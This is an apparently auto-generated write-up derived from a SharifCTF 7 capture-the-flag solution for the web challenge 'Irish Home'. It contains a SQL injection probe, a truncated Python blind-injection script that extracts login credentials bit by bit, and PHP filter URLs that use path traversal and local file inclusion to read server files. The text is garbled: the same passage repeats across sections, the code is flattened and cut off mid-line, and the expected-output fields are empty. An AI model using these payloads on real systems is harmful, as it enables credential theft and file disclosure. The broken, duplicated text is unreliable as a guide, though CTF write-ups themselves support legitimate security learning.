# web 200 irish home

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C6AE44EF0779129E`
> Repository: p4-team/ctf
> Original path: 2016-12-16-sharifctf7/web_200_irish_home/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2016-12-16-sharifctf7/web_200_irish_home/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** 2016 12 16 Sharifctf 7
**Difficulty:** 

## Description

http://ctf.sharif.edu:8082/login.php is vulnerable to a sql injection a" or '1'='1';# returns SQL injection detected So the website returns error if we got more than 0 rows in response, we are able to get the username and password bit by bit using a script: import sys import requests url = "http://ctf.sharif.edu:8082/login.php" def query(payload): data = { "username":payload, "password":"lololo" } r = requests.post(url=url, data=data) if(r.text.find("SQL") == -1): return 0 else: return 1 def queryLetter(payload): b = "" for i in range(8): b += str(query(payload.format(str(i)))) print(b[::-1]) return (int(b[::-1], 2)) def boo(querry): print(queryLetter("admin\" or (1=(ASCII(SUBSTR("+querry+",

## Concept

http://ctf.sharif.edu:8082/login.php is vulnerable to a sql injection a" or '1'='1';# returns SQL injection detected So the website returns error if we got more than 0 rows in response, we are able to get the username and password bit by bit using a script: import sys import requests url = "http://ctf.sharif.edu:8082/login.php" def query(payload): data = { "username":payload, "password":"lololo" } r = requests.post(url=url, data=data) if(r.text.find("SQL") == -1): return 0 else: return 1 def queryLetter(payload): b = "" for i in range(8): b += str(query(payload.format(str(i)))) print(b[::-1]) return (int(b[::-1], 2)) def boo(querry): print(queryLetter("admin\" or (1=(ASCII(SUBSTR("+querry+",

## Objective

Reproduce the documented solution for web 200 irish home and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Irish Home (web, 200 points, 56 solves)
- Irish Home (web, 200 points, 56 solves) (command 2)

## Tools

python

## Phases

### exploitation: Irish Home (web, 200 points, 56 solves)

http://ctf.sharif.edu:8082/login.php is vulnerable to a sql injection a" or '1'='1';# returns SQL injection detected So the website returns error if we got more than 0 rows in response, we are able to get the username and password bit by bit using a script: import sys import requests url = "http://ctf.sharif.edu:8082/login.php" def query(payload): data = { "username":payload, "password":"lololo" } r = requests.post(url=url, data=data) if(r.text.find("SQL") == -1): return 0 else: return 1 def que

Documented artifact:
Another vuln is in the `http://ctf.sharif.edu:8082/pages/show.php` script, a path traversal and a lfi

We can use php filters to read any files:

http://ctf.sharif.edu:8082/pages/show.php?page=php://filter/read=convert.base64-encode/resource=../delete

gives us:

**Expected:** Gives us:

### exploitation: Irish Home (web, 200 points, 56 solves) (command 2)

http://ctf.sharif.edu:8082/login.php is vulnerable to a sql injection a" or '1'='1';# returns SQL injection detected So the website returns error if we got more than 0 rows in response, we are able to get the username and password bit by bit using a script: import sys import requests url = "http://ctf.sharif.edu:8082/login.php" def query(payload): data = { "username":payload, "password":"lololo" } r = requests.post(url=url, data=data) if(r.text.find("SQL") == -1): return 0 else: return 1 def que

Documented artifact:
And http://ctf.sharif.edu:8082/pages/show.php?page=php://filter/read=convert.base64-encode/resource=../deleted_3d5d9c1910e7c7/flag finally gives us the script that allows us to get the flag:

`<REDACTED_FLAG>`

**Expected:** Gives us:

## Source

- Repository: `p4-team/ctf`
- Path: `2016-12-16-sharifctf7/web_200_irish_home/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2016-12-16-sharifctf7/web_200_irish_home/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
